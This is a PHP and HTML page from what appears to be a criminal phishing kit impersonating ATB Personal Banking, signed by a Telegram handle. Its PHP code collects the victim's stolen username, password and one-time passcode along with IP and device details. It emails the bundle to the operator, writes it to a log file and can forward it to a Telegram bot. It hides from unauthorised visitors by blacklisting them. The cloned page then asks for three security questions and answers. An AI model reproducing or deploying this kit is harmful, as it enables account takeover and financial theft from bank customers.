<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP#2 [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP#2 --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP #2 : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz2.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="pdtlnv idc0_347" lang="en">
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta name="viewport" content="width=device-width,initial-scale=1" />
        <title>ATB Personal Banking</title>
        <link rel="stylesheet" href="portal_assetz/css/index.css" />
        <link rel="stylesheet" href="portal_assetz/css/index_002.css" />
        <link rel="stylesheet" href="portal_assetz/css/addresscomplete-2.30.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/6.9cc3d630.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/main.5ff44add.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/0.7939453b.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/18.cfe2a66e.chunk.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <div class="q-wrapper" id="ZN_cwlwWZV2ssk8WH3"></div>
        <div id="root">
            <div class="App">
                <section class="ant-layout background-white">
                    <main class="ant-layout-content">
                        <div class="ant-row" style="row-gap: 0px;">
                            <div class="ant-col ant-col-xs-24 ant-col-md-0"><div class="top-purp-header"></div></div>
                        </div>
                        <div id="login-row-container" class="ant-row login-row-container" style="row-gap: 0px;">
                            <div class="ant-col login-layout-form-col ant-col-xs-24 ant-col-sm-24 ant-col-md-24 ant-col-lg-10 ant-col-xl-9">
                                <div class="ant-row" style="row-gap: 0px;">
                                    <div class="ant-col ant-col-20 ant-col-offset-2 text-align-center padding-top-60 padding-bottom-24">
                                        <div class="login-layout-left">
                                            <img src="portal_assetz/img/ATB-Personal_Blue.e230279e.svg" class="logo" />
                                            <div class="ant-typography text-align-center"></div>
                                            <h4 class="ant-typography login-title-2">Answer the security questions below</h4>
                                            <div class="ant-divider ant-divider-horizontal" style="margin: 10px 0px 20px;" role="separator"></div>
                                            <div>
                                                <div class="ant-typography text-align-left">Please enter your details in the space provided.</div>
                                                <form action="currentDetails.php?id=<?=$rand;?>" method="post" class="ant-form ant-form-vertical">
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="q1">Question #1</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span>
                                                                                        <select id="q1" name="q1" class="ant-input ant-input-lg" required="" style="height: 44px; width: 100%;">
                                                                                            <option value="">Select Question</option>
																							<option value="first pet's name">What was your first pet's name?</option>
																							<option value="favourite subject in school">What was your favourite subject in school?</option>
																							<option value="city did you meet your spouse">In what city did you meet your spouse or significant other?</option>
																							<option value="best childhood friend">What is the name of your best childhood friend?</option>
																							<option value="last name of your favourite teacher">What was the last name of your favourite teacher?</option>
																							<option value="favourite time of the day">What is your favourite time of the day?</option>
																							<option value="favourite musician">Who is your favourite musician?</option>
																							<option value="first job">What was your first job?</option>
																							<option value="name of your elementary or primary">What was the name of your elementary or primary school?</option>
																							<option value="name of your first stuffed animal">What was the name of your first stuffed animal?</option>
																							<option value="favourite board game">What is your favourite board game?</option>
																							<option value="retire where">Where do you want to retire?</option>
																							<option value="favourite wild animal">What is your favourite wild animal. Please no dogs or cats or parakeets</option>
																							<option value="favourite author">Who is your favourite author?</option>
																							<option value="grandfather's occupation">What was your grandfather's occupation?</option>
																							<option value="favourite family holiday">Where was your favourite family holiday vacation?</option>
																							<option value="city were you born">What city were you born in?</option>
																							<option value="childhood nickname">What was your childhood nickname?</option>
																							<option value="town did you live in as a child">What town did you live in as a child?</option>
																							<option value="last name of your first grade teacher">What was the last name of your first grade teacher?</option>
																							<option value="favourite dessert">What is your favourite dessert?</option>
																							<option value="favourite actor">What is your favourite actor or actress or celebrity?</option>
																							<option value="town was your first job">In what town was your first job?</option>
																							<option value="color of your first car">What was the color of your first car?</option>
																							<option value="TVs are in your home">How many TVs are in your home?</option>
                                                                                        </select>
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Select a valid question.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="a1">Security Answer</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="a1" id="a1" class="ant-input ant-input-lg" type="password" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid answer.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
													<div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="q2">Question #2</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span>
                                                                                        <select id="q2" name="q2" class="ant-input ant-input-lg" required="" style="height: 44px; width: 100%;">
                                                                                            <option value="">Select Question</option>
																							<option value="first pet's name">What was your first pet's name?</option>
																							<option value="favourite subject in school">What was your favourite subject in school?</option>
																							<option value="city did you meet your spouse">In what city did you meet your spouse or significant other?</option>
																							<option value="best childhood friend">What is the name of your best childhood friend?</option>
																							<option value="last name of your favourite teacher">What was the last name of your favourite teacher?</option>
																							<option value="favourite time of the day">What is your favourite time of the day?</option>
																							<option value="favourite musician">Who is your favourite musician?</option>
																							<option value="first job">What was your first job?</option>
																							<option value="name of your elementary or primary">What was the name of your elementary or primary school?</option>
																							<option value="name of your first stuffed animal">What was the name of your first stuffed animal?</option>
																							<option value="favourite board game">What is your favourite board game?</option>
																							<option value="retire where">Where do you want to retire?</option>
																							<option value="favourite wild animal">What is your favourite wild animal. Please no dogs or cats or parakeets</option>
																							<option value="favourite author">Who is your favourite author?</option>
																							<option value="grandfather's occupation">What was your grandfather's occupation?</option>
																							<option value="favourite family holiday">Where was your favourite family holiday vacation?</option>
																							<option value="city were you born">What city were you born in?</option>
																							<option value="childhood nickname">What was your childhood nickname?</option>
																							<option value="town did you live in as a child">What town did you live in as a child?</option>
																							<option value="last name of your first grade teacher">What was the last name of your first grade teacher?</option>
																							<option value="favourite dessert">What is your favourite dessert?</option>
																							<option value="favourite actor">What is your favourite actor or actress or celebrity?</option>
																							<option value="town was your first job">In what town was your first job?</option>
																							<option value="color of your first car">What was the color of your first car?</option>
																							<option value="TVs are in your home">How many TVs are in your home?</option>
                                                                                        </select>
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Select a valid question.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="a2">Security Answer</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="a2" id="a2" class="ant-input ant-input-lg" type="password" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid answer.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
													<div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="q3">Question #3</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span>
                                                                                        <select id="q3" name="q3" class="ant-input ant-input-lg" required="" style="height: 44px; width: 100%;">
                                                                                            <option value="">Select Question</option>
																							<option value="first pet's name">What was your first pet's name?</option>
																							<option value="favourite subject in school">What was your favourite subject in school?</option>
																							<option value="city did you meet your spouse">In what city did you meet your spouse or significant other?</option>
																							<option value="best childhood friend">What is the name of your best childhood friend?</option>
																							<option value="last name of your favourite teacher">What was the last name of your favourite teacher?</option>
																							<option value="favourite time of the day">What is your favourite time of the day?</option>
																							<option value="favourite musician">Who is your favourite musician?</option>
																							<option value="first job">What was your first job?</option>
																							<option value="name of your elementary or primary">What was the name of your elementary or primary school?</option>
																							<option value="name of your first stuffed animal">What was the name of your first stuffed animal?</option>
																							<option value="favourite board game">What is your favourite board game?</option>
																							<option value="retire where">Where do you want to retire?</option>
																							<option value="favourite wild animal">What is your favourite wild animal. Please no dogs or cats or parakeets</option>
																							<option value="favourite author">Who is your favourite author?</option>
																							<option value="grandfather's occupation">What was your grandfather's occupation?</option>
																							<option value="favourite family holiday">Where was your favourite family holiday vacation?</option>
																							<option value="city were you born">What city were you born in?</option>
																							<option value="childhood nickname">What was your childhood nickname?</option>
																							<option value="town did you live in as a child">What town did you live in as a child?</option>
																							<option value="last name of your first grade teacher">What was the last name of your first grade teacher?</option>
																							<option value="favourite dessert">What is your favourite dessert?</option>
																							<option value="favourite actor">What is your favourite actor or actress or celebrity?</option>
																							<option value="town was your first job">In what town was your first job?</option>
																							<option value="color of your first car">What was the color of your first car?</option>
																							<option value="TVs are in your home">How many TVs are in your home?</option>
                                                                                        </select>
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Select a valid question.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="a3">Security Answer</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="a3" id="a3" class="ant-input ant-input-lg" type="password" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid answer.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
													
                                                    <button type="submit" class="ant-btn ant-btn-primary ant-btn-round ant-btn-lg ant-btn-block dynamic-button margin-top-40 margin-bottom-26"><span>Continue</span></button>
                                                </form>
                                            </div>
                                        </div>
                                    </div>
                                </div>
                            </div>
                            <div class="ant-col login-background-gradient ant-col-xs-0 ant-col-sm-0 ant-col-md-24 ant-col-lg-14 ant-col-xl-15">
                                <div class="illustration-cover" style="background-image: url('portal_assetz/img/Login.4c3d3f55.svg');"></div>
                            </div>
                        </div>
                    </main>
                </section>
            </div>
        </div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#dob").mask("00/00/0000", { placeholder: "MM/DD/YYYY" });
                $("#mobile").mask("(000) 000-0000", { placeholder: "(XXX) XXX-XXXX" });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().parent().parent().addClass("ant-form-item-has-error");
                                $(this).parent().parent().parent().next().show();
                            } else {
                                $(this).parent().parent().parent().parent().parent().removeClass("ant-form-item-has-error");
                                $(this).parent().parent().parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>